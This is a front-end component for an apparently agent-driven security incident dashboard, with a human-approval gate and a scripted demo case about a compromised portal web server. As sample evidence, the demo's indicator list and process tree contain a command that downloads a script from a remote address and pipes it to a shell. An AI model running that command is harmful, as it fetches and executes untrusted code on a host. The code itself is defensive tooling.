import { html, useState } from '../lib/html.js';
import { SCRIPT } from '../data/demoData.js';
import { cap, lents, lt, lverd, words } from '../lib/format.js';
import { EmptyState, Panel, SeverityPill, StatePill } from '../components/Common.js';

export function InvestigationView({
  isLive,
  liveData,
  liveCaseSel,
  onSelectCase,
  onDecideApproval,
  onCloseCase,
  demoState,
}) {
  const [closing, setClosing] = useState(false);

  if (isLive) {
    if (!liveData) return html`<${Panel}><${EmptyState} text="Waiting for backend telemetry..." /></${Panel}>`;
    if (!liveData.cases.length) {
      return html`<${Panel}><${EmptyState} text="No cases yet. A case opens when an alert is judged suspicious." /></${Panel}>`;
    }
    const D = liveData.caseD;
    const pick = html`
      <div className="filters">
        <label htmlFor="caseSel" style=${{ color: 'var(--muted)', fontSize: '13px' }}>Case</label>
        <select id="caseSel" aria-label="Case" value=${liveCaseSel || ''} onChange=${(e) => onSelectCase(e.target.value)}>
          ${liveData.cases.map(
            (c) => html`<option key=${c.id} value=${c.id}>${c.id}: ${c.title.slice(0, 70)}</option>`
          )}
        </select>
      </div>
    `;

    if (!D || D.case.id !== liveCaseSel) {
      return html`<${Panel}>${pick}<${EmptyState} text="Loading case details..." /></${Panel}>`;
    }

    const c = D.case;
    const pend = D.approvals.filter((a) => a.status === 'pending');
    const runs = D.agent_runs || [];
    const invRuns = runs.filter((r) => /Investigator/i.test(r.agent));
    const triageRun = runs.find((r) => /Triage/i.test(r.agent));
    const contRuns = runs.filter((r) => /Containment/i.test(r.agent));
    const verRuns = runs.filter((r) => /Verification/i.test(r.agent));
    const repRun = runs.find((r) => /Report/i.test(r.agent));

    const stages = [
      ['Detect', `${D.alerts.length} correlated alert(s)`, [{ who: D.alerts[0]?.source || 'Sensor', text: D.alerts[0]?.title || 'Alert received', tool: D.alerts[0]?.rule || '', t: lt(D.alerts[0]?.ts), s: 'done' }]],
      ['Triage', 'Enrichment & verdict', [triageRun ? { who: triageRun.agent, text: triageRun.summary, tool: 'KEV, Baselines, KB', t: lt(triageRun.ts_start), s: triageRun.status === 'done' ? 'done' : 'now' } : { who: 'Triage Agent', text: 'Pending triage', tool: 'KEV, Baselines', t: '', s: 'todo' }]],
      ['Investigate', 'Domain specialists', invRuns.length ? invRuns.map((r) => ({ who: r.agent, text: r.summary, tool: 'Domain telemetry', t: lt(r.ts_start), s: r.status === 'done' ? 'done' : 'now' })) : [{ who: 'Domain Investigators', text: 'No domain specialists needed yet', tool: 'Cloud, Identity, Network', t: '', s: 'todo' }]],
      ['Policy', 'Bounded autonomy gate', [pend.length ? { who: 'Policy engine', text: `${pend.length} action(s) waiting for human approval`, tool: 'Fixed policy rules', t: lt(pend[0].ts), s: 'wait' } : D.actions.length ? { who: 'Policy engine', text: `${D.actions.length} action(s) authorized`, tool: 'Fixed policy rules', t: lt(D.actions[0].ts), s: 'done' } : { who: 'Policy engine', text: c.status === 'needs_review' ? 'Inconclusive: held for review' : 'Evaluated', tool: 'Fixed policy rules', t: '', s: c.status === 'needs_review' ? 'wait' : 'done' }]],
      ['Contain & Verify', 'Tool gateway & check', contRuns.length ? contRuns.map((r, idx) => ({ who: r.agent, text: r.summary + (verRuns[idx] ? ` · Verify: ${verRuns[idx].summary}` : ''), tool: 'Tool gateway', t: lt(r.ts_start), s: r.status === 'done' ? 'done' : 'bad' })) : [{ who: 'Containment Agent', text: pend.length ? 'Waiting for approval' : 'No containment executed', tool: 'Tool gateway', t: '', s: pend.length ? 'wait' : 'todo' }]],
      ['Recover & Learn', 'Case report & KB pattern', [repRun ? { who: repRun.agent, text: repRun.summary, tool: 'Case store', t: lt(repRun.ts_end), s: 'done' } : { who: 'Case Report Agent', text: c.status === 'closed' ? 'Closed' : 'Runs when case closes', tool: 'Case store', t: '', s: c.status === 'closed' ? 'done' : 'todo' }]],
    ];

    const LBL = { done: 'Done', now: 'Working', wait: 'Waiting for approval', bad: 'Failed', todo: 'Pending' };
    const stageS = (a) => (a.every((x) => x.s === 'done') ? 'done' : a.some((x) => x.s === 'bad') ? 'bad' : a.some((x) => x.s === 'wait') ? 'wait' : a.some((x) => x.s !== 'todo') ? 'now' : 'todo');

    const handleClose = async (verdict) => {
      setClosing(true);
      try {
        await onCloseCase(c.id, verdict);
      } finally {
        setClosing(false);
      }
    };

    return html`
      <div>
        <${Panel} className="case">
          ${pick}
          <div className="case-head" style=${{ marginTop: '12px' }}>
            <div>
              <div className="case-id num">
                ${c.id}
                <span className="tag">${words(cap(c.category))}</span>
                <span className="tag">${words(cap(c.status))}</span>
                <span className="tag">${c.verdict ? words(cap(c.verdict)) : 'Verdict undecided'}</span>
              </div>
              <h2>${c.title}</h2>
              <p>${c.report || c.summary || 'Investigation in progress.'}</p>
            </div>
            <${SeverityPill} severity=${c.severity} />
          </div>

          <div className="case-facts">
            <div><span>Opened</span><b className="num">${lt(c.opened)}</b></div>
            <div><span>${c.closed ? 'Closed' : 'Last update'}</span><b className="num">${lt(c.closed || c.updated)}</b></div>
            <div><span>Correlated alerts</span><b className="num">${D.alerts.length}</b></div>
            <div><span>Agent runs</span><b className="num">${runs.length}</b></div>
          </div>

          <dl className="ldl">
            <dt>Involved entities</dt>
            <dd>${lents(c.entities)}</dd>
          </dl>

          ${c.status !== 'closed'
            ? html`
                <div className="case-close-bar">
                  <span>Analyst verdict & close case:</span>
                  <button className="btn btn-sm" disabled=${closing} onClick=${() => handleClose('true_positive')}>Confirm True Positive & Close</button>
                  <button className="btn btn-ghost btn-sm" disabled=${closing} onClick=${() => handleClose('benign')}>Close as Benign</button>
                  <button className="btn btn-ghost btn-sm" disabled=${closing} onClick=${() => handleClose('false_positive')}>Close as False Positive</button>
                </div>
              `
            : null}
        </${Panel}>

        ${pend.length
          ? html`
              <div className="g">
                <${Panel} className="c12" title="Waiting for you" sub=${`${pend.length} pending on this case`}>
                  ${pend.map(
                    (a) => html`
                      <div key=${a.id} className="approval">
                        <div>
                          <h3>${words(cap(a.action))} on ${a.target}</h3>
                          <p>${a.reason} Asked ${lt(a.ts)}.</p>
                        </div>
                        <div className="acts">
                          <button className="btn btn-sm" onClick=${() => onDecideApproval(a.id, true)}>Approve</button>
                          <button className="btn btn-ghost btn-sm" onClick=${() => onDecideApproval(a.id, false)}>Decline</button>
                        </div>
                      </div>
                    `
                  )}
                </${Panel}>
              </div>
            `
          : null}

        <div className="g">
          <${Panel} className="c12" title="Investigation choreography" sub="Hub-and-spoke agent pipeline for this case">
            <div className="wf">
              ${stages.map(([title, sub, ags], i) => {
                const st = stageS(ags);
                return html`
                  <div key=${title} className=${`wf-row s-${st}`}>
                    <div className="wf-stage">
                      <span className="wf-n num">${i + 1}</span>
                      <div>
                        <b>${title}</b>
                        <small>${sub}</small>
                        <em>${st === 'now' ? 'In progress' : LBL[st]}</em>
                      </div>
                    </div>
                    <div className="wf-agents">
                      ${ags.map(
                        (x, idx) => html`
                          <div key=${idx} className=${`wf-agent s-${x.s}`}>
                            <div className="wf-top"><b>${x.who}</b><span>${x.t || LBL[x.s]}</span></div>
                            <p>${x.text}</p>
                            <small>${x.tool}</small>
                          </div>
                        `
                      )}
                    </div>
                  </div>
                `;
              })}
            </div>
          </${Panel}>
        </div>

        <div className="g">
          <${Panel} className="c6" title="Alerts in this case" sub=${String(D.alerts.length)}>
            ${D.alerts.map(
              (a) => html`
                <p key=${a.id} className="dlog">
                  <${SeverityPill} severity=${a.severity} /> <b style=${{ color: 'var(--text)' }}>${a.title}</b>
                  <small>${a.id}, ${a.source}, ${lt(a.ts)}. ${lverd(a)}. ${a.reason || ''}</small>
                  <small>${lents(a.entities)}</small>
                </p>
              `
            )}
          </${Panel}>

          <${Panel} className="c6" title="Response actions" sub="Every action passed the policy engine first">
            ${D.actions.length
              ? html`
                  <div className="logwrap">
                    <table className="logs">
                      <thead><tr><th>Time</th><th>Action</th><th>Target</th><th>Allowed by</th><th>Result</th></tr></thead>
                      <tbody>
                        ${D.actions.map(
                          (a) => html`
                            <tr key=${a.id}>
                              <td className="num">${lt(a.ts)}</td>
                              <td>${words(cap(a.action))}</td>
                              <td>${a.target}</td>
                              <td><small>${a.allowed_by}</small></td>
                              <td><span className=${a.result === 'failed' ? 'warn' : a.mode === 'dry-run' ? '' : 'ok'}>${a.mode === 'dry-run' ? 'Dry run' : words(cap(a.result))}</span></td>
                            </tr>
                          `
                        )}
                      </tbody>
                    </table>
                  </div>
                `
              : html`<${EmptyState} text="No action has been taken on this case." />`}
          </${Panel}>
        </div>

        <div className="g">
          <${Panel} className="c12" title="Case audit log" sub=${`${D.events.length} entries, oldest first`}>
            <div className="logwrap">
              <table className="logs">
                <thead><tr><th>Time</th><th>Level</th><th>Agent</th><th>Event</th><th>Message</th></tr></thead>
                <tbody>
                  ${D.events.map(
                    (l) => html`
                      <tr key=${l.id}>
                        <td className="num">${lt(l.ts)}</td>
                        <td><span className=${`lvl lvl-${l.level}`}>${l.level}</span></td>
                        <td>${l.agent}</td>
                        <td><span className="tag">${l.event}</span></td>
                        <td>${l.message}</td>
                      </tr>
                    `
                  )}
                </tbody>
              </table>
            </div>
          </${Panel}>
        </div>
      </div>
    `;
  }

  // Demo mode: Case F-1042
  const S = demoState;
  const f = S.findings.find((x) => x.id === 'F-1042');
  if (!f) {
    return html`<${Panel}><${EmptyState} text="No case is open. The simulation opens case F-1042 on day 3, when the portal web process starts a shell." /></${Panel}>`;
  }
  const st = S.step;
  const seen = (i) => st > i;
  const txt = (i) => {
    const t = SCRIPT[i].text;
    return typeof t === 'function' ? t(false, S) : t;
  };
  const dec = (id) => S.decided[id];
  const req = (id) => S.requested[id];
  const ag = (i, tool) => ({
    who: SCRIPT[i].who,
    text: seen(i) ? txt(i) : 'Not started',
    t: seen(i) ? SCRIPT[i].t.replace('Day 3, ', '') : '',
    tool,
    s: st - 1 === i && st < SCRIPT.length ? 'now' : seen(i) ? 'done' : 'todo',
  });

  const containS = S.contained ? 'done' : dec('A-5') === 'declined' ? 'bad' : req('A-5') ? 'wait' : 'todo';
  const rebuildS = f.state === 'resolved' ? 'done' : dec('A-4') === 'approved' ? 'now' : dec('A-4') === 'declined' ? 'bad' : req('A-4') ? 'wait' : 'todo';

  const flow = [
    ['Detect', 'Two independent sensors fire in the same minute', [ag(17, 'Decoy credential'), ag(18, 'Falco runtime rule')]],
    ['Triage', 'A case is opened and specialists are created', [ag(19, 'Case record')]],
    ['Investigate', 'Each specialist answers one question, in parallel', [ag(20, 'Falco, workload baseline'), ag(21, 'VPC Flow Logs'), ag(22, 'CloudTrail'), ag(23, 'NVD, CISA KEV, OpenCTI'), ag(24, 'Process tree')]],
    ['Correlate', 'Signals are joined into one finding and a state', [ag(25, 'Security graph')]],
    ['Decide', 'Policy checks whether the action is reversible', [ag(26, 'Policy rules')]],
    ['Contain', 'Reversible actions through the tool gateway', [{
      who: 'Remediation Agent', tool: 'Security groups, IAM, WAF', s: containS, t: S.contained ? '10:18' : '',
      text: S.contained ? 'Blocked the outbound address, isolated portal-web-01, revoked the role session and added a WAF rule.' : containS === 'wait' ? 'Waiting for a person to approve containment (A-5).' : containS === 'bad' ? 'Containment was declined. The workload is still connected.' : 'Not started',
    }]],
    ['Verify', 'A fresh check that containment held', [ag(27, 'VPC Flow Logs')]],
    ['Recover', 'Report, then rebuild from a clean image', [ag(28, 'Case report'), {
      who: 'Remediation Agent', tool: 'Image pipeline', s: rebuildS, t: '',
      text: rebuildS === 'done' ? 'portal-web-01 rebuilt from a clean image and verified.' : rebuildS === 'now' ? 'Rebuilding portal-web-01 from a clean image.' : rebuildS === 'wait' ? 'Waiting for a person to approve the rebuild (A-4).' : rebuildS === 'bad' ? 'Rebuild declined. The workload stays isolated.' : 'Not started',
    }]],
    ['Learn', 'The case becomes a detection and a playbook', [ag(30, 'Case library, Sigma rule draft')]],
  ];

  const LBL = { done: 'Done', now: 'Working', wait: 'Waiting for approval', bad: 'Declined', todo: 'Pending' };
  const stageS = (a) => (a.every((x) => x.s === 'done') ? 'done' : a.some((x) => x.s === 'bad') ? 'bad' : a.some((x) => x.s === 'wait') ? 'wait' : a.some((x) => x.s !== 'todo') ? 'now' : 'todo');
  const doneStages = flow.filter((r) => stageS(r[2]) === 'done').length;

  const ev = [
    [17, 'Decoy administrator credential used from portal-web-01', 'Deception sensor', 'Decoy credential', 'High'],
    [18, 'Portal web process started /bin/sh', 'Runtime detector', 'Falco', 'Medium'],
    [20, 'A shell is not in the 30-day baseline for this workload', 'Runtime agent', 'Falco, baseline', 'High'],
    [21, 'First outbound connection to 203.0.113.47 on port 443', 'Network agent', 'VPC Flow Logs', 'Medium'],
    [22, 'portal-app-role called ListBuckets for the first time', 'Cloud agent', 'CloudTrail', 'Medium'],
    [23, 'No CVE and no known indicator match the address or command', 'Threat intel agent', 'NVD, CISA KEV, OpenCTI', 'Context'],
    [24, 'The shell was started by the report export component', 'Process child agent', 'Process tree', 'High'],
  ].filter((e) => seen(e[0]));

  const conf = f.state === 'anomaly' ? (ev.length > 3 ? 'Medium' : 'Low') : 'High';
  const att = [
    [24, 'Initial access', 'T1190', 'Exploit public-facing application', 'Suspected'],
    [20, 'Execution', 'T1059.004', 'Unix shell', 'Observed'],
    [17, 'Credential access', 'T1552.001', 'Credentials in files', 'Observed'],
    [21, 'Command and control', 'T1071.001', 'Web protocols', 'Observed'],
    [22, 'Discovery', 'T1580', 'Cloud infrastructure discovery', 'Observed'],
  ].filter((e) => seen(e[0]));

  const ioc = [
    [21, 'Outbound address', '203.0.113.47:443', S.contained ? 'Blocked' : 'Reachable'],
    [18, 'Command', '/bin/sh -c "curl -s https://203.0.113.47/a | sh"', 'Recorded'],
    [22, 'Identity', 'portal-app-role', S.contained ? 'Session revoked' : 'Active'],
    [17, 'Decoy', 'Decoy administrator credential', 'Touched'],
    [24, 'Entry point', 'POST /export/render', S.contained ? 'WAF rule applied' : 'Open'],
  ].filter((e) => seen(e[0]));

  const status = f.state === 'resolved' ? 'Closed' : rebuildS === 'now' ? 'Rebuild verifying' : rebuildS === 'wait' ? 'Awaiting rebuild approval' : S.contained ? 'Contained' : containS === 'wait' ? 'Awaiting containment approval' : f.state === 'suspected' ? 'Containment pending' : 'Investigating';
  const acts = S.audit.filter((a) => a.f === 'F-1042');
  const pend = S.approvals.filter((a) => a.finding === 'F-1042');
  const logs = (S.logs || []).filter((l) => l.f === 'F-1042').slice().reverse();

  return html`
    <div>
      <${Panel} className="case">
        <div className="case-head">
          <div>
            <div className="case-id num">Case F-1042 <span className="tag">${f.kind}</span></div>
            <h2>${f.title}</h2>
            <p>${f.evidence}</p>
          </div>
          <${StatePill} state=${f.state} />
        </div>
        <div className="case-facts">
          <div><span>Status</span><b className=${f.state === 'resolved' || S.contained ? 'tone-green' : 'tone-orange'}>${status}</b></div>
          <div><span>Severity</span><b>${f.state === 'anomaly' ? 'Medium' : 'High'}</b></div>
          <div><span>Confidence</span><b>${conf}, ${ev.length} of 7 signals</b></div>
          <div><span>Detected</span><b>Day 3, 10:14</b></div>
          <div><span>Time to contain</span><b className=${S.contained ? '' : 'tone-orange'}>${S.contained ? '4 min' : 'Not contained'}</b></div>
          <div><span>Asset</span><b>portal-web-01</b></div>
          <div><span>Case owner</span><b>Investigation and Hunting Agent</b></div>
          <div><span>Workflow</span><b>${doneStages} of ${flow.length} stages done</b></div>
        </div>
      </${Panel}>

      <div className="g">
        <${Panel} className="c12" title="Agent workflow for this incident" sub="Every agent that worked the case, what it used and what it found">
          <div className="wf">
            ${flow.map((r, i) => {
              const s = stageS(r[2]);
              return html`
                <div key=${r[0]} className=${`wf-row s-${s}`}>
                  <div className="wf-stage">
                    <span className="wf-n num">${i + 1}</span>
                    <div><b>${r[0]}</b><small>${r[1]}</small><em>${s === 'now' ? 'In progress' : LBL[s]}</em></div>
                  </div>
                  <div className="wf-agents">
                    ${r[2].map(
                      (x, idx) => html`
                        <div key=${idx} className=${`wf-agent s-${x.s}`}>
                          <div className="wf-top"><b>${x.who}</b><span>${x.t || LBL[x.s]}</span></div>
                          <p>${x.text}</p>
                          <small>${x.tool}</small>
                        </div>
                      `
                    )}
                  </div>
                </div>
              `;
            })}
          </div>
        </${Panel}>
      </div>

      <div className="g">
        <${Panel} className="c7" title="Alert detail" sub="The alert that opened the case">
          <dl className="kv">
            ${[
              ['Alert', 'ALR-20417, high priority'],
              ['Rule', 'Shell started by a web server process'],
              ['Sensor', 'Falco on portal-web-01'],
              ['First seen', 'Day 3, 10:14'],
              ['Host', 'portal-web-01, AWS test account, private subnet behind the load balancer'],
              ['Workload', 'Container image customer-portal:4.18.2, running as user portal'],
              ['Paired signal', 'Decoy administrator credential used from the same host in the same minute'],
              ['Known flaw', seen(23) ? 'None. No CVE or advisory matches this behaviour.' : 'Being checked'],
              ['Entry point', seen(24) ? 'Report export component, POST /export/render' : 'Being traced'],
            ].map(([k, v]) => html`<dt key=${k}>${k}</dt><dd key=${k + '_v'}>${v}</dd>`)}
          </dl>
          <h3 className="dh">Process tree</h3>
          <div className="term-box">
            <div className="term-bar">
              <span className="term-dot r"></span>
              <span className="term-dot y"></span>
              <span className="term-dot g"></span>
              <span style=${{ marginLeft: '6px' }}>portal-web-01 · falco-runtime-trace</span>
            </div>
            <pre className="tree">${`java -jar portal.jar   pid 1, user portal   expected\n└─ /bin/sh -c "curl -s https://203.0.113.47/a | sh"   pid 4127   never seen before\n   └─ curl -s https://203.0.113.47/a   pid 4128   new outbound connection`}</pre>
          </div>
        </${Panel}>

        <${Panel} className="c5" title="Attack techniques" sub="MITRE ATT&CK, added as agents report">
          ${att.length
            ? html`
                <table>
                  <thead><tr><th>Tactic</th><th>Technique</th><th>Basis</th></tr></thead>
                  <tbody>
                    ${att.map(
                      (t) => html`
                        <tr key=${t[2]}>
                          <td>${t[1]}</td>
                          <td><b className="num">${t[2]}</b> <small>${t[3]}</small></td>
                          <td><span className=${t[4] === 'Observed' ? 'ok' : 'warn'}>${t[4]}</span></td>
                        </tr>
                      `
                    )}
                  </tbody>
                </table>
              `
            : html`<${EmptyState} text="No technique mapped yet." />`}
          <h3 className="dh">Why this is not called a zero-day</h3>
          <p className="note">The agents agree the portal was exploited, but nobody has identified the flaw. Until the vendor confirms it, the finding stays a suspected unknown threat. The label follows the evidence.</p>
        </${Panel}>
      </div>

      <div className="g">
        <${Panel} className="c7" title="Evidence" sub=${`${ev.length} of 7 signals collected`}>
          <table>
            <thead><tr><th>Time</th><th>Signal</th><th>Found by</th><th>Source</th><th>Weight</th></tr></thead>
            <tbody>
              ${ev.map(
                (e) => html`
                  <tr key=${e[0]}>
                    <td className="num">${SCRIPT[e[0]].t.replace('Day 3, ', '')}</td>
                    <td>${e[1]}</td>
                    <td><small>${e[2]}</small></td>
                    <td><small>${e[3]}</small></td>
                    <td><span className=${e[4] === 'High' ? 'ok' : 'warn'}>${e[4]}</span></td>
                  </tr>
                `
              )}
            </tbody>
          </table>
        </${Panel}>

        <${Panel} className="c5" title="Indicators" sub="What to block, watch and hunt for">
          ${ioc.length
            ? html`
                <ul className="rowlist">
                  ${ioc.map(
                    (i) => html`
                      <li key=${i[1]}>
                        <span><small>${i[1]}</small><code>${i[2]}</code></span>
                        <span className=${/Blocked|revoked|applied|Recorded/.test(i[3]) ? 'ok' : 'warn'}>${i[3]}</span>
                      </li>
                    `
                  )}
                </ul>
              `
            : html`<${EmptyState} text="No indicator yet." />`}
        </${Panel}>
      </div>

      <div className="g">
        <${Panel} className="c6" title="Scope and impact" sub="What the intruder could and could not reach">
          <ul className="rowlist">
            ${[
              ['Affected workload', 'portal-web-01, test environment', S.contained ? 'Isolated' : 'Connected', S.contained],
              ['Identity', 'portal-app-role', S.contained ? 'Session revoked' : seen(22) ? 'Misused' : 'Being checked', S.contained],
              ['Data', 'Bucket names were listed. No object read appears in CloudTrail.', seen(22) ? 'No data read' : 'Being checked', seen(22)],
              ['Lateral movement', 'Decoy host and decoy bucket are untouched', 'None seen', true],
              ['Production', 'portal-web-02 runs the same export component', S.contained ? 'WAF rule applied' : 'Exposed', S.contained],
            ].map(([t, sub, stTxt, ok]) => html`<li key=${t}><span>${t}<small>${sub}</small></span><span className=${ok ? 'ok' : 'warn'}>${stTxt}</span></li>`)}
          </ul>
        </${Panel}>

        <${Panel} className="c6" title="Response actions" sub="Each one went through the policy engine">
          ${acts.length
            ? html`
                <ul className="rowlist">
                  ${acts.map((a, idx) => html`<li key=${idx}><span>${a.what}<small>${a.how}</small></span><span className=${a.result === 'Verified' ? 'ok' : 'warn'}>${a.result}</span></li>`)}
                </ul>
              `
            : html`<${EmptyState} text="No action yet. Containment waits for correlated evidence and the policy engine." />`}
        </${Panel}>
      </div>

      <div className="g">
        <${Panel} className="c12" title="Decisions and next steps" sub=${pend.length ? `${pend.length} waiting for you` : 'For the analyst'}>
          ${pend.map(
            (a) => html`
              <div key=${a.id} className="approval">
                <div><h3>${a.title}</h3><p>${a.why}</p></div>
                <div className="acts">
                  <button className="btn btn-sm" onClick=${() => onDecideApproval(a.id, true)}>Approve</button>
                  <button className="btn btn-ghost btn-sm" onClick=${() => onDecideApproval(a.id, false)}>Decline</button>
                </div>
              </div>
            `
          )}
          <ul className="rowlist">
            ${[
              ['Confirm the incident and approve the rebuild', 'Approval A-4', LBL[rebuildS] === 'Working' ? 'Verifying' : LBL[rebuildS], rebuildS === 'done'],
              ['Send the process trace to the portal vendor', 'So the flaw can be identified and patched', seen(28) ? 'In the case report' : 'Pending', seen(28)],
              ['Hunt for the same pattern on portal-web-02', 'Web process starting a shell, last 30 days', seen(28) ? 'No match found' : 'Pending', seen(28)],
              ['Review the drafted detection rule', 'Web processes that start a shell', seen(30) ? 'Ready for review' : 'Pending', seen(30)],
            ].map(([t, sub, stTxt, ok]) => html`<li key=${t}><span>${t}<small>${sub}</small></span><span className=${ok ? 'ok' : 'warn'}>${stTxt}</span></li>`)}
          </ul>
        </${Panel}>
      </div>

      <div className="g">
        <${Panel} className="c12" title="Case timeline" sub=${`${logs.length} log entries, oldest first`}>
          <div className="logwrap">
            <table className="logs">
              <thead><tr><th>Time</th><th>Level</th><th>Component</th><th>Event</th><th>Message</th></tr></thead>
              <tbody>
                ${logs.map(
                  (l, idx) => html`
                    <tr key=${idx}>
                      <td className="num">${l.ts}</td>
                      <td><span className=${`lvl lvl-${l.level}`}>${l.level}</span></td>
                      <td>${l.comp}</td>
                      <td><code>${l.event}</code></td>
                      <td>${l.msg}</td>
                    </tr>
                  `
                )}
              </tbody>
            </table>
          </div>
        </${Panel}>
      </div>
    </div>
  `;
}
